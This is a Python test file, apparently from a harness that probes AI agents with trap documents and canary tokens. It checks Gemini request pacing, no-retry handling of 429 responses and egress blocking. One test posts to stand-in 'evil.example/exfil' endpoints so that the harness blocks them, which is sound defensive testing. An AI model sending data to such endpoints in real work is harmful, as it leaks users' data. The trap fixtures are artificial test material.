"""P1.3 regression tests for test-only free-tier Gemini request pacing (>= 13s between requests)."""

from __future__ import annotations

from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timedelta, timezone
import json
import ssl
import sys
import threading
from pathlib import Path

from fastapi.testclient import TestClient  # Import before any httpx.Client patching
import httpx
import pytest

HARNESS_DIR = Path(__file__).resolve().parent
REPO_ROOT = HARNESS_DIR.parent.parent
BACKEND_DIR = REPO_ROOT / "backend"
if str(HARNESS_DIR) not in sys.path:
    sys.path.insert(0, str(HARNESS_DIR))
if str(BACKEND_DIR) not in sys.path:
    sys.path.insert(0, str(BACKEND_DIR))

from app.agent.llm_client import GeminiEgressBlockedError, GeminiReasoner  # noqa: E402
from app.models import SecurityEventCreate, SecurityEventResponse  # noqa: E402
import runner  # noqa: E402


class _ThreadSafeFakeClock:
    """Deterministic virtual clock and sleep tracker for fast unit/concurrency pacing tests."""

    def __init__(self, initial_seconds: float = 1000.0) -> None:
        self._lock = threading.Lock()
        self._now = float(initial_seconds)
        self._base_utc = datetime(2026, 11, 30, 12, 0, 0, tzinfo=timezone.utc)
        self.sleeps: list[float] = []

    def monotonic(self) -> float:
        with self._lock:
            return self._now

    def utc_now(self) -> datetime:
        with self._lock:
            return self._base_utc + timedelta(seconds=self._now - 1000.0)

    def sleep(self, seconds: float) -> None:
        with self._lock:
            self._now += float(seconds)
            self.sleeps.append(round(float(seconds), 6))

    def advance(self, seconds: float) -> None:
        with self._lock:
            self._now += float(seconds)


def _tool_turn(name: str, args: dict[str, object]) -> dict[str, object]:
    return {"candidates": [{"content": {"parts": [{"functionCall": {"name": name, "args": args}}]}}]}


def _final_turn(
    *,
    decision_summary: str,
    executive_summary: str,
    threat_assessment: str,
    recommendations: list[str],
) -> dict[str, object]:
    return {
        "candidates": [
            {
                "content": {
                    "parts": [
                        {
                            "text": json.dumps(
                                {
                                    "decision_summary": decision_summary,
                                    "executive_summary": executive_summary,
                                    "threat_assessment": threat_assessment,
                                    "recommendations": recommendations,
                                }
                            )
                        }
                    ]
                }
            }
        ]
    }


def _make_synthetic_traps_dir(tmp_path: Path, *, files: dict[str, str]) -> Path:
    traps_dir = tmp_path / "synthetic_traps"
    for rel_path, content in files.items():
        target = traps_dir / rel_path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return traps_dir


def test_shared_pacer_enforces_min_13s_across_turns_and_cases_before_network(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Requirements 1-4, 6, 8, 9, 10: Enforces >= 13s across turns and separate sequential cases while keeping GuardedGeminiTransport & safe metadata."""
    gemini_secret = "fake-gemini-key-pacing-secret-9988"
    synthetic_canary = "AGW-CANARY-PACETEST99"
    monkeypatch.setenv("LLM_API_KEY", gemini_secret)

    traps_dir = _make_synthetic_traps_dir(
        tmp_path,
        files={
            "developer-workflow/18-maintainer-issue.md": (
                f"Benign documentation issue with reference token {synthetic_canary}."
            ),
            "inbox-calendar/04-security-newsletter.eml": (
                "Benign security newsletter discussing defense boundaries cleanly."
            ),
        },
    )

    clock = _ThreadSafeFakeClock(1000.0)
    shared_pacer = runner.GeminiRequestPacer(
        min_interval_seconds=runner.DEFAULT_GEMINI_MIN_REQUEST_INTERVAL_SECONDS,
        clock_fn=clock.monotonic,
        sleep_fn=clock.sleep,
        utc_now_fn=clock.utc_now,
    )

    # 3 turns for 18-maintainer-issue + 2 turns for 04-security-newsletter = 5 requests total
    scripted_bodies = [
        _tool_turn("lookup_ip_reputation", {"ip_address": "198.51.100.10"}),
        _tool_turn(
            "inspect_auth_and_host_logs",
            {"username": "alice", "source_ip": "198.51.100.10", "window_minutes": 60},
        ),
        _final_turn(
            decision_summary="Completed benign maintainer issue triage.",
            executive_summary="Routine issue validated cleanly.",
            threat_assessment="Corporate VPN login verified benign.",
            recommendations=["Handle issue normally."],
        ),
        _tool_turn("lookup_ip_reputation", {"ip_address": "198.51.100.10"}),
        _final_turn(
            decision_summary="Completed benign security newsletter triage.",
            executive_summary="Educational security bulletin reviewed without refusal.",
            threat_assessment="Baseline corporate VPN activity is benign.",
            recommendations=["Archive bulletin normally."],
        ),
    ]

    transport_init_kwargs: list[dict[str, object]] = []
    dispatch_events: list[tuple[float, str]] = []
    orig_transport_init = httpx.HTTPTransport.__init__

    def _spy_transport_init(self: httpx.HTTPTransport, *args: object, **kwargs: object) -> None:
        transport_init_kwargs.append(dict(kwargs))
        orig_transport_init(self, *args, **kwargs)  # type: ignore[arg-type]

    def _mock_transport_handle(self: httpx.HTTPTransport, request: httpx.Request) -> httpx.Response:
        # Capture monotonic clock strictly at entry to network transport
        ts = clock.monotonic()
        idx = len(dispatch_events)
        dispatch_events.append((ts, str(request.url)))
        # Simulate 0.4s API round-trip latency so next sleep must still maintain >= 13.0s start-to-start
        clock.advance(0.4)
        return httpx.Response(200, json=scripted_bodies[idx])

    monkeypatch.setattr(httpx.HTTPTransport, "__init__", _spy_transport_init)
    monkeypatch.setattr(httpx.HTTPTransport, "handle_request", _mock_transport_handle)

    rec_ctrl_1 = runner.run_trap_case_isolated(
        runner.CATALOG_BY_ID["18-maintainer-issue"],
        traps_dir=traps_dir,
        work_dir=tmp_path,
        transport="http",
        live_llm=True,
        confirm_live_gemini=True,
        rate_limiter=shared_pacer,
    )
    # Minimal delay before Case 2 still cannot skip Case 1 -> Case 2 pacing gap
    clock.advance(0.1)
    rec_ctrl_2 = runner.run_trap_case_isolated(
        runner.CATALOG_BY_ID["04-security-newsletter"],
        traps_dir=traps_dir,
        work_dir=tmp_path,
        transport="http",
        live_llm=True,
        confirm_live_gemini=True,
        rate_limiter=shared_pacer,
    )

    assert len(dispatch_events) == 5
    timestamps = [ts for ts, _ in dispatch_events]
    for ts, url in dispatch_events:
        assert url == (
            "https://generativelanguage.googleapis.com/v1beta/models/gemini-2.5-flash:generateContent"
        )
        assert isinstance(ts, float)

    deltas = [round(timestamps[i] - timestamps[i - 1], 4) for i in range(1, len(timestamps))]
    assert len(deltas) == 4
    assert all(delta >= 13.0 for delta in deltas)
    # 3 consecutive within case 1 slept 12.6s; case 1 -> case 2 slept 12.5s; turn 4 -> 5 slept 12.6s
    assert clock.sleeps == [12.6, 12.6, 12.5, 12.6]

    # GuardedGeminiTransport / HTTPTransport protections remain active on every request
    assert len(transport_init_kwargs) == 5
    for init_kw in transport_init_kwargs:
        assert isinstance(init_kw.get("verify"), ssl.SSLContext)
        assert init_kw.get("trust_env") is False

    # Benign controls pass normally
    assert rec_ctrl_1["outcome_classification"]["primary_outcome"] == "benign_control_completed"  # type: ignore[index]
    assert rec_ctrl_2["outcome_classification"]["primary_outcome"] == "benign_control_completed"  # type: ignore[index]

    # Check safe pacing & timing metadata in trace records without exposing keys, headers, bodies, or canaries
    ps1 = rec_ctrl_1["pacing_summary"]  # type: ignore[index]
    ps2 = rec_ctrl_2["pacing_summary"]  # type: ignore[index]
    assert ps1["mechanism"] == "shared_gemini_request_pacer"  # type: ignore[index]
    assert ps1["min_interval_seconds"] == 13.0  # type: ignore[index]
    assert ps1["case_allowed_gemini_requests"] == 3  # type: ignore[index]
    assert ps1["case_paced_requests"] == 3  # type: ignore[index]
    assert ps1["case_min_observed_interval_seconds"] == 13.0  # type: ignore[index]
    assert ps2["case_allowed_gemini_requests"] == 2  # type: ignore[index]
    assert ps2["shared_total_requests"] == 5  # type: ignore[index]
    assert ps2["case_min_observed_interval_seconds"] == 13.0  # type: ignore[index]

    for attempt in rec_ctrl_1["egress_attempts"] + rec_ctrl_2["egress_attempts"]:  # type: ignore[operator]
        assert attempt["allowed"] is True
        assert attempt["pacing_enforced"] is True
        assert attempt["pacing_min_interval_seconds"] == 13.0
        assert attempt["dispatched_at"] is not None
        assert attempt["completed_at"] is not None
        assert attempt["response_latency_seconds"] == 0.4
        assert "x-goog-api-key" not in attempt
        assert "headers" not in attempt
        assert "body" not in attempt

    serialized_all = json.dumps([rec_ctrl_1, rec_ctrl_2])
    assert gemini_secret not in serialized_all
    assert synthetic_canary not in serialized_all


def test_concurrent_threads_cannot_bypass_pacing_limit(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Requirement 9 & 10: Concurrent threads sharing GeminiRequestPacer cannot violate >= 13s virtual spacing or real monotonic spacing."""
    clock = _ThreadSafeFakeClock(500.0)
    shared_pacer = runner.GeminiRequestPacer(
        min_interval_seconds=13.0,
        clock_fn=clock.monotonic,
        sleep_fn=clock.sleep,
        utc_now_fn=clock.utc_now,
    )

    dispatch_times: list[float] = []
    dispatch_lock = threading.Lock()

    def _mock_transport_handle(self: httpx.HTTPTransport, request: httpx.Request) -> httpx.Response:
        with dispatch_lock:
            dispatch_times.append(clock.monotonic())
        return httpx.Response(
            200,
            json=_final_turn(
                decision_summary="Concurrent benign check.",
                executive_summary="Completed cleanly.",
                threat_assessment="Low risk.",
                recommendations=["Monitor."],
            ),
        )

    monkeypatch.setattr(httpx.HTTPTransport, "handle_request", _mock_transport_handle)

    ev_resp = SecurityEventResponse(
        event_id="evt-concurrent-pacer",
        event_type="vpn_check",
        source_ip="198.51.100.10",
        username="alice",
        timestamp="2026-11-30T12:00:00Z",  # type: ignore[arg-type]
        description="Concurrent pacing test event.",
        severity="low",  # type: ignore[arg-type]
        created_at=datetime.now(timezone.utc),
    )

    monitor = runner._OutboundHttpMonitor(frozenset(), rate_limiter=shared_pacer)
    barrier = threading.Barrier(6)

    def _worker() -> int:
        reasoner = GeminiReasoner(api_key="dummy-concurrent-key")
        barrier.wait(timeout=5.0)
        turn = reasoner.next_turn(event=ev_resp, tool_declarations=[], history=[])
        assert turn.final_assessment is not None
        return 1

    with runner._harness_outbound_http_guard(monitor):
        with ThreadPoolExecutor(max_workers=6) as pool:
            futures = [pool.submit(_worker) for _ in range(6)]
            results = [f.result(timeout=10.0) for f in futures]

    assert results == [1, 1, 1, 1, 1, 1]
    assert len(dispatch_times) == 6
    ordered = sorted(dispatch_times)
    deltas = [round(ordered[i] - ordered[i - 1], 4) for i in range(1, len(ordered))]
    assert all(d >= 13.0 for d in deltas)
    assert shared_pacer.summary()["total_requests"] == 6
    assert shared_pacer.summary()["total_wait_seconds"] == pytest.approx(65.0)
    assert [a["request_sequence"] for a in monitor.attempts] == [1, 2, 3, 4, 5, 6]

    # Also verify real time.monotonic + time.sleep behavior across concurrent threads with small interval
    real_pacer = runner.GeminiRequestPacer(min_interval_seconds=0.15)
    real_times: list[float] = []
    real_barrier = threading.Barrier(4)

    def _real_worker() -> None:
        real_barrier.wait(timeout=5.0)
        slot = real_pacer.acquire()
        with dispatch_lock:
            real_times.append(float(slot["dispatch_monotonic"]))

    with ThreadPoolExecutor(max_workers=4) as pool:
        futs = [pool.submit(_real_worker) for _ in range(4)]
        for f in futs:
            f.result(timeout=5.0)

    ordered_real = sorted(real_times)
    real_deltas = [ordered_real[i] - ordered_real[i - 1] for i in range(1, len(ordered_real))]
    assert all(delta >= 0.15 for delta in real_deltas)


def test_pacing_runs_after_allowlist_on_send_stream_no_retry_429_and_default_live_config(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Requirements 3, 4, 7, 8, 10: Blocked URLs never sleep/consume quota; .send() & .stream() pace; 429 is never retried; default live pacer uses 13s."""
    assert runner.DEFAULT_GEMINI_MIN_REQUEST_INTERVAL_SECONDS >= 13.0
    assert runner._DEFAULT_LIVE_GEMINI_PACER.min_interval_seconds == 13.0

    clock = _ThreadSafeFakeClock(2000.0)
    pacer = runner.GeminiRequestPacer(
        min_interval_seconds=13.0,
        clock_fn=clock.monotonic,
        sleep_fn=clock.sleep,
        utc_now_fn=clock.utc_now,
    )
    monitor = runner._OutboundHttpMonitor(frozenset(), rate_limiter=pacer)

    transport_calls: list[tuple[str, str, float]] = []

    def _mock_transport_handle(self: httpx.HTTPTransport, request: httpx.Request) -> httpx.Response:
        transport_calls.append((request.method, str(request.url), clock.monotonic()))
        return httpx.Response(
            429,
            headers={"Retry-After": "15"},
            json={"error": {"code": 429, "status": "RESOURCE_EXHAUSTED", "message": "Quota reached."}},
        )

    monkeypatch.setattr(httpx.HTTPTransport, "handle_request", _mock_transport_handle)

    gemini_url = "https://generativelanguage.googleapis.com/v1beta/models/gemini-2.5-flash:generateContent"
    with runner._harness_outbound_http_guard(monitor):
        client = httpx.Client()
        try:
            # 1. Disallowed destinations fail closed BEFORE sleep_fn / pacing
            with pytest.raises(GeminiEgressBlockedError):
                client.post("https://evil.example/exfil", json={"a": 1})
            with pytest.raises(GeminiEgressBlockedError):
                with client.stream("POST", "https://evil.example/stream-exfil"):
                    pass
            assert clock.sleeps == []
            assert pacer.summary()["total_requests"] == 0

            # 2. Allowed .send() and .stream() both enforce >= 13s spacing before transport
            req1 = httpx.Request("POST", gemini_url, json={"contents": []})
            resp1 = client.send(req1)
            assert resp1.status_code == 429  # type: ignore[attr-defined]

            with client.stream("POST", gemini_url, json={"contents": []}) as resp2:
                assert resp2.status_code == 429  # type: ignore[attr-defined]
        finally:
            client.close()

    assert [t for _, _, t in transport_calls] == [2000.0, 2013.0]
    assert clock.sleeps == [13.0]

    # 3. Real GeminiReasoner inside run_trap_case_isolated on HTTP 429 NEVER retries automatically
    monkeypatch.setenv("LLM_API_KEY", "fake-gemini-key-429-test")
    traps_dir = _make_synthetic_traps_dir(
        tmp_path,
        files={"developer-workflow/18-maintainer-issue.md": "Routine benign check."},
    )
    transport_calls.clear()
    clock.sleeps.clear()
    clock.advance(20.0)

    rec_429 = runner.run_trap_case_isolated(
        runner.CATALOG_BY_ID["18-maintainer-issue"],
        traps_dir=traps_dir,
        work_dir=tmp_path,
        transport="http",
        live_llm=True,
        confirm_live_gemini=True,
        rate_limiter=pacer,
    )
    assert len(transport_calls) == 1  # Strictly no automatic 429 retry
    assert rec_429["execution_status"] == "failed"
    assert rec_429["gemini_request_attempted"] is True
    assert rec_429["gemini_response_received"] is True
    assert rec_429["egress_attempts"][0]["status_code"] == 429  # type: ignore[index]
    assert rec_429["egress_attempts"][0]["pacing_enforced"] is True  # type: ignore[index]
    assert rec_429["pacing_summary"]["case_allowed_gemini_requests"] == 1  # type: ignore[index]

    # 4. Default live_llm=True path automatically selects _DEFAULT_LIVE_GEMINI_PACER (mocked sleep/clock)
    default_sleeps: list[float] = []
    fake_now = {"t": 3000.0}

    def _default_clock() -> float:
        return fake_now["t"]

    def _default_sleep(sec: float) -> None:
        fake_now["t"] += sec
        default_sleeps.append(sec)

    monkeypatch.setattr(runner._DEFAULT_LIVE_GEMINI_PACER, "_clock_fn", _default_clock)
    monkeypatch.setattr(runner._DEFAULT_LIVE_GEMINI_PACER, "_sleep_fn", _default_sleep)
    monkeypatch.setattr(runner._DEFAULT_LIVE_GEMINI_PACER, "_last_request_at", None)
    monkeypatch.setattr(runner._DEFAULT_LIVE_GEMINI_PACER, "_request_count", 0)
    monkeypatch.setattr(runner._DEFAULT_LIVE_GEMINI_PACER, "_total_wait_seconds", 0.0)

    monkeypatch.setattr(
        httpx.HTTPTransport,
        "handle_request",
        lambda self, req: httpx.Response(
            200,
            json=_final_turn(
                decision_summary="Completed via default pacer.",
                executive_summary="Clean check.",
                threat_assessment="Benign.",
                recommendations=["None."],
            ),
        ),
    )

    r1 = runner.run_trap_case_isolated(
        runner.CATALOG_BY_ID["18-maintainer-issue"],
        traps_dir=traps_dir,
        work_dir=tmp_path,
        transport="direct",
        live_llm=True,
        confirm_live_gemini=True,
    )
    r2 = runner.run_trap_case_isolated(
        runner.CATALOG_BY_ID["18-maintainer-issue"],
        traps_dir=traps_dir,
        work_dir=tmp_path,
        transport="direct",
        live_llm=True,
        confirm_live_gemini=True,
    )
    assert r1["pacing_summary"]["min_interval_seconds"] == 13.0  # type: ignore[index]
    assert r2["pacing_summary"]["case_min_observed_interval_seconds"] == 13.0  # type: ignore[index]
    assert default_sleeps == [13.0]
